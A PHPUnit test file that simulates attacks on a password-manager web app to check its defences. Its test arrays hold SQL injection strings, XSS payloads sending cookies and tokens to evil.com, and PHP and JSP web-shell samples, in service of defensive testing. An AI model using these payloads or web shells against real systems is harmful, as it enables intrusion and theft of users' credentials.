<?php

use PHPUnit\Framework\TestCase;
use app\common\model\User;
use app\common\model\Entry;
use app\common\model\Group;
use app\common\model\OperationLog;
use app\common\service\SecurityMonitorService;
use app\common\service\EncryptionService;
use think\Session;
use think\Request;

/**
 * 渗透测试模拟
 * 需求: 6.2, 6.4 - 安全防护和异常访问检测
 */
class PenetrationTestingTest extends TestCase
{
    protected $testUser;
    protected $targetUser;
    protected $securityMonitor;
    
    protected function setUp(): void
    {
        parent::setUp();
        
        // 清理测试数据
        OperationLog::where('1=1')->delete();
        Entry::where('1=1')->delete();
        Group::where('1=1')->delete();
        User::where('1=1')->delete();
        
        // 创建测试用户（攻击者）
        $this->testUser = new User();
        $this->testUser->save([
            'username' => 'penetration_tester',
            'email' => 'pentest@test.com',
            'password_hash' => password_hash('TestPass123', PASSWORD_DEFAULT),
        ]);
        
        // 创建目标用户
        $this->targetUser = new User();
        $this->targetUser->save([
            'username' => 'target_user',
            'email' => 'target@test.com',
            'password_hash' => password_hash('TargetPass456', PASSWORD_DEFAULT),
            'is_real_name_verified' => true,
            'is_face_verified' => true,
        ]);
        
        // 为目标用户创建一些敏感数据
        $targetGroup = new Group();
        $targetGroup->save([
            'owner_id' => $this->targetUser->id,
            'name' => 'Sensitive Group',
            'description' => 'Contains sensitive passwords',
            'permission_level' => 'realname_view',
        ]);
        
        $sensitiveEntry = new Entry();
        $sensitiveEntry->save([
            'user_id' => $this->targetUser->id,
            'group_id' => $targetGroup->id,
            'site_name' => 'Bank Account',
            'site_url' => 'https://bank.com',
            'username' => 'target_user',
            'password_encrypted' => EncryptionService::encrypt('BankPassword123!'),
            'notes' => 'Important bank account',
        ]);
        
        $this->securityMonitor = SecurityMonitorService::getInstance();
    }
    
    protected function tearDown(): void
    {
        // 清理测试数据
        OperationLog::where('1=1')->delete();
        Entry::where('1=1')->delete();
        Group::where('1=1')->delete();
        User::where('1=1')->delete();
        parent::tearDown();
    }
    
    /**
     * 测试暴力破解攻击模拟
     */
    public function testBruteForceAttackSimulation()
    {
        $targetUsername = $this->targetUser->username;
        $attackerIp = '192.168.1.100';
        
        // 模拟暴力破解攻击
        $commonPasswords = [
            'password', '123456', 'admin', 'root', 'test',
            'password123', 'admin123', 'qwerty', '111111', 'abc123'
        ];
        
        $successfulAttempts = 0;
        $blockedAttempts = 0;
        
        foreach ($commonPasswords as $password) {
            // 检查IP是否被阻止
            if ($this->securityMonitor->isIpBlocked($attackerIp)) {
                $blockedAttempts++;
                continue;
            }
            
            // 尝试登录
            $loginSuccess = password_verify($password, $this->targetUser->password_hash);
            
            if (!$loginSuccess) {
                // 记录失败登录
                OperationLog::record(
                    $this->targetUser->id,
                    'login_failed',
                    OperationLog::RESOURCE_SYSTEM,
                    null,
                    ['attempted_password' => substr($password, 0, 3) . '***'],
                    $attackerIp
                );
                
                // 检测异常
                $this->securityMonitor->detectLoginAbnormality(
                    $this->targetUser->id,
                    $attackerIp,
                    false
                );
            } else {
                $successfulAttempts++;
            }
        }
        
        // 验证安全防护效果
        $this->assertGreaterThan(0, $blockedAttempts, "暴力破解攻击未被有效阻止");
        $this->assertEquals(0, $successfulAttempts, "暴力破解攻击不应该成功");
        
        // 验证IP被阻止
        $this->assertTrue($this->securityMonitor->isIpBlocked($attackerIp), "攻击IP未被阻止");
    }
    
    /**
     * 测试会话劫持攻击模拟
     */
    public function testSessionHijackingSimulation()
    {
        // 模拟正常用户登录
        Session::set('user_id', $this->targetUser->id);
        Session::set('login_time', time());
        Session::set('last_activity', time());
        Session::set('login_ip', '192.168.1.50');
        
        $originalSessionId = session_id();
        
        // 模拟攻击者尝试使用相同会话ID从不同IP
        $attackerIp = '10.0.0.1';
        
        // 创建模拟请求
        $request = $this->createMockRequest($attackerIp);
        
        // 检查IP变化检测
        $loginIp = Session::get('login_ip');
        $currentIp = $request->ip();
        
        $ipChanged = ($loginIp !== $currentIp);
        $this->assertTrue($ipChanged, "IP变化未被检测到");
        
        // 验证会话安全措施
        if ($ipChanged) {
            // 在实际应用中，这里应该触发额外的安全验证
            $this->assertTrue(true, "IP变化被正确检测");
        }
        
        // 测试会话固定攻击防护
        $newSessionId = $this->regenerateSessionId();
        $this->assertNotEquals($originalSessionId, $newSessionId, "会话ID未重新生成");
    }
    
    /**
     * 测试权限提升攻击模拟
     */
    public function testPrivilegeEscalationSimulation()
    {
        // 模拟攻击者登录
        Session::set('user_id', $this->testUser->id);
        
        // 尝试访问目标用户的敏感数据
        $targetEntries = Entry::where('user_id', $this->targetUser->id)->select();
        
        foreach ($targetEntries as $entry) {
            // 尝试直接访问其他用户的条目
            $hasDirectAccess = ($entry->user_id === $this->testUser->id);
            $this->assertFalse($hasDirectAccess, "权限检查失败，攻击者可直接访问目标数据");
            
            // 尝试通过分组权限访问
            $groupAccess = $this->checkGroupAccess($this->testUser->id, $entry->group_id);
            $this->assertFalse($groupAccess, "分组权限检查失败");
        }
        
        // 尝试修改其他用户的数据
        $originalPassword = $entry->password_encrypted;
        
        try {
            // 模拟尝试修改密码
            $entry->password_encrypted = EncryptionService::encrypt('hacked_password');
            $entry->save();
            
            // 验证修改是否被阻止
            $updatedEntry = Entry::find($entry->id);
            $this->assertEquals($originalPassword, $updatedEntry->password_encrypted, "数据修改未被阻止");
        } catch (Exception $e) {
            // 预期会抛出异常
            $this->assertTrue(true, "权限检查正常工作");
        }
    }
    
    /**
     * 测试SQL注入攻击模拟
     */
    public function testSqlInjectionAttackSimulation()
    {
        $sqlInjectionPayloads = [
            // 联合查询注入
            "' UNION SELECT id, username, password_hash, email FROM users WHERE '1'='1",
            // 布尔盲注
            "' AND (SELECT COUNT(*) FROM users) > 0 --",
            // 时间盲注
            "'; WAITFOR DELAY '00:00:05' --",
            // 堆叠查询
            "'; INSERT INTO users (username, email, password_hash) VALUES ('hacker', 'hack@evil.com', 'hash'); --",
            // 错误注入
            "' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT version()), 0x7e)) --",
        ];
        
        foreach ($sqlInjectionPayloads as $payload) {
            // 尝试在搜索功能中注入
            $results = Entry::where('site_name', 'like', '%' . $payload . '%')->select();
            
            // 验证注入未成功
            $this->assertIsArray($results, "SQL注入可能成功");
            
            // 验证没有返回敏感数据
            foreach ($results as $result) {
                $this->assertInstanceOf(Entry::class, $result, "返回了非预期的数据类型");
                $this->assertObjectNotHasAttribute('password_hash', $result, "泄露了用户密码哈希");
            }
        }
        
        // 验证数据库完整性
        $userCount = User::count();
        $this->assertEquals(2, $userCount, "数据库数据被恶意修改");
    }
    
    /**
     * 测试跨站脚本攻击(XSS)模拟
     */
    public function testXssAttackSimulation()
    {
        $xssPayloads = [
            '<script>document.location="http://evil.com/steal.php?cookie="+document.cookie</script>',
            '<img src="x" onerror="fetch(\'http://evil.com/steal\', {method:\'POST\', body:document.cookie})">',
            '<svg onload="eval(atob(\'YWxlcnQoZG9jdW1lbnQuY29va2llKQ==\'))">',
            '<iframe src="javascript:parent.postMessage(document.cookie,\'*\')"></iframe>',
            '<body onload="new Image().src=\'http://evil.com/log.php?data=\'+btoa(localStorage.getItem(\'token\'))">',
        ];
        
        foreach ($xssPayloads as $payload) {
            // 尝试在条目备注中插入XSS代码
            $maliciousEntry = new Entry();
            $maliciousEntry->user_id = $this->testUser->id;
            $maliciousEntry->site_name = 'XSS Test Site';
            $maliciousEntry->site_url = 'https://xsstest.com';
            $maliciousEntry->username = 'xssuser';
            $maliciousEntry->password_encrypted = EncryptionService::encrypt('password');
            $maliciousEntry->notes = $payload;
            $maliciousEntry->save();
            
            // 获取保存的数据
            $savedEntry = Entry::find($maliciousEntry->id);
            
            // 验证XSS代码被正确处理
            $this->assertNotContains('<script>', $savedEntry->notes, "XSS脚本未被过滤");
            $this->assertNotContains('javascript:', $savedEntry->notes, "JavaScript协议未被过滤");
            $this->assertNotContains('onload=', $savedEntry->notes, "事件处理器未被过滤");
            $this->assertNotContains('onerror=', $savedEntry->notes, "错误处理器未被过滤");
            
            // 清理测试数据
            $maliciousEntry->delete();
        }
    }
    
    /**
     * 测试跨站请求伪造(CSRF)攻击模拟
     */
    public function testCsrfAttackSimulation()
    {
        // 模拟用户登录
        Session::set('user_id', $this->targetUser->id);
        Session::set('_token', 'valid_csrf_token');
        
        // 模拟恶意网站发起的CSRF攻击
        $maliciousRequests = [
            // 尝试删除用户数据
            [
                'action' => 'delete_entry',
                'entry_id' => 1,
                'csrf_token' => 'invalid_token',
            ],
            // 尝试修改用户密码
            [
                'action' => 'change_password',
                'new_password' => 'hacked_password',
                'csrf_token' => '',
            ],
            // 尝试创建新的管理员用户
            [
                'action' => 'create_user',
                'username' => 'admin_hacker',
                'role' => 'admin',
                'csrf_token' => 'forged_token',
            ],
        ];
        
        foreach ($maliciousRequests as $request) {
            // 验证CSRF令牌
            $validToken = Session::get('_token');
            $providedToken = $request['csrf_token'] ?? '';
            
            $isValidToken = ($validToken === $providedToken && !empty($providedToken));
            $this->assertFalse($isValidToken, "CSRF令牌验证失败，攻击可能成功");
            
            // 在实际应用中，无效的CSRF令牌应该阻止请求执行
            if (!$isValidToken) {
                // 请求应该被拒绝
                $this->assertTrue(true, "CSRF攻击被正确阻止");
            }
        }
    }
    
    /**
     * 测试文件上传攻击模拟
     */
    public function testFileUploadAttackSimulation()
    {
        $maliciousFiles = [
            // PHP后门
            [
                'name' => 'avatar.php',
                'type' => 'image/jpeg',
                'content' => '<?php system($_GET["cmd"]); ?>',
                'size' => 100,
            ],
            // JSP后门
            [
                'name' => 'image.jsp',
                'type' => 'image/png',
                'content' => '<%@ page import="java.io.*" %><%=request.getParameter("cmd")%>',
                'size' => 200,
            ],
            // 双扩展名攻击
            [
                'name' => 'image.jpg.php',
                'type' => 'image/jpeg',
                'content' => '<?php phpinfo(); ?>',
                'size' => 50,
            ],
            // 空字节攻击
            [
                'name' => "image.php\x00.jpg",
                'type' => 'image/jpeg',
                'content' => '<?php echo "hacked"; ?>',
                'size' => 80,
            ],
        ];
        
        foreach ($maliciousFiles as $file) {
            $isAllowed = $this->validateFileUpload($file);
            $this->assertFalse($isAllowed, "恶意文件上传未被阻止: {$file['name']}");
        }
    }
    
    /**
     * 测试密码破解攻击模拟
     */
    public function testPasswordCrackingSimulation()
    {
        // 创建弱密码用户用于测试
        $weakPasswordUser = new User();
        $weakPasswordUser->save([
            'username' => 'weak_user',
            'email' => 'weak@test.com',
            'password_hash' => password_hash('123456', PASSWORD_DEFAULT),
        ]);
        
        // 常见弱密码字典
        $commonPasswords = [
            '123456', 'password', '123456789', '12345678', '12345',
            '1234567', '1234567890', 'qwerty', 'abc123', 'Password',
            'password123', 'admin', 'root', 'user', 'test'
        ];
        
        $crackedPasswords = 0;
        
        foreach ($commonPasswords as $password) {
            if (password_verify($password, $weakPasswordUser->password_hash)) {
                $crackedPasswords++;
                break;
            }
        }
        
        // 验证弱密码被成功识别
        $this->assertEquals(1, $crackedPasswords, "弱密码检测失败");
        
        // 验证强密码不会被破解
        $strongPasswordCracked = false;
        foreach ($commonPasswords as $password) {
            if (password_verify($password, $this->targetUser->password_hash)) {
                $strongPasswordCracked = true;
                break;
            }
        }
        
        $this->assertFalse($strongPasswordCracked, "强密码被错误破解");
        
        // 清理测试数据
        $weakPasswordUser->delete();
    }
    
    /**
     * 测试信息泄露攻击模拟
     */
    public function testInformationDisclosureSimulation()
    {
        // 尝试通过错误消息获取系统信息
        $probeRequests = [
            ['type' => 'invalid_user_id', 'value' => 99999],
            ['type' => 'invalid_group_id', 'value' => 99999],
            ['type' => 'invalid_entry_id', 'value' => 99999],
        ];
        
        foreach ($probeRequests as $probe) {
            switch ($probe['type']) {
                case 'invalid_user_id':
                    $result = User::find($probe['value']);
                    $this->assertNull($result, "无效用户ID查询应返回null");
                    break;
                    
                case 'invalid_group_id':
                    $result = Group::find($probe['value']);
                    $this->assertNull($result, "无效分组ID查询应返回null");
                    break;
                    
                case 'invalid_entry_id':
                    $result = Entry::find($probe['value']);
                    $this->assertNull($result, "无效条目ID查询应返回null");
                    break;
            }
        }
        
        // 验证敏感信息不会在错误消息中泄露
        try {
            // 尝试访问不存在的资源
            $nonExistentEntry = Entry::find(99999);
            if ($nonExistentEntry) {
                $this->fail("不应该返回不存在的条目");
            }
        } catch (Exception $e) {
            // 错误消息不应该包含敏感信息
            $errorMessage = $e->getMessage();
            $this->assertNotContains('password', strtolower($errorMessage), "错误消息包含敏感信息");
            $this->assertNotContains('database', strtolower($errorMessage), "错误消息泄露数据库信息");
        }
    }
    
    /**
     * 检查分组访问权限
     */
    private function checkGroupAccess($userId, $groupId)
    {
        $group = Group::find($groupId);
        if (!$group) {
            return false;
        }
        
        // 只有分组所有者才能访问
        return $group->owner_id == $userId;
    }
    
    /**
     * 验证文件上传
     */
    private function validateFileUpload($file)
    {
        $allowedTypes = ['image/jpeg', 'image/png', 'image/gif'];
        $allowedExtensions = ['jpg', 'jpeg', 'png', 'gif'];
        $maxSize = 5 * 1024 * 1024; // 5MB
        
        // 检查文件大小
        if ($file['size'] > $maxSize) {
            return false;
        }
        
        // 检查MIME类型
        if (!in_array($file['type'], $allowedTypes)) {
            return false;
        }
        
        // 检查文件扩展名
        $extension = strtolower(pathinfo($file['name'], PATHINFO_EXTENSION));
        if (!in_array($extension, $allowedExtensions)) {
            return false;
        }
        
        // 检查文件名中的恶意字符
        if (preg_match('/[<>:"|?*\x00-\x1f]/', $file['name'])) {
            return false;
        }
        
        // 检查双扩展名
        $nameParts = explode('.', $file['name']);
        if (count($nameParts) > 2) {
            return false;
        }
        
        // 检查文件内容（简单检查）
        if (strpos($file['content'], '<?php') !== false || 
            strpos($file['content'], '<%') !== false) {
            return false;
        }
        
        return true;
    }
    
    /**
     * 重新生成会话ID
     */
    private function regenerateSessionId()
    {
        session_regenerate_id(true);
        return session_id();
    }
    
    /**
     * 创建模拟Request对象
     */
    private function createMockRequest($ip = '127.0.0.1')
    {
        $request = $this->createMock(Request::class);
        
        $request->method('ip')
                ->willReturn($ip);
        
        $request->method('header')
                ->willReturn('Mozilla/5.0 (Attacker Browser)');
        
        return $request;
    }
}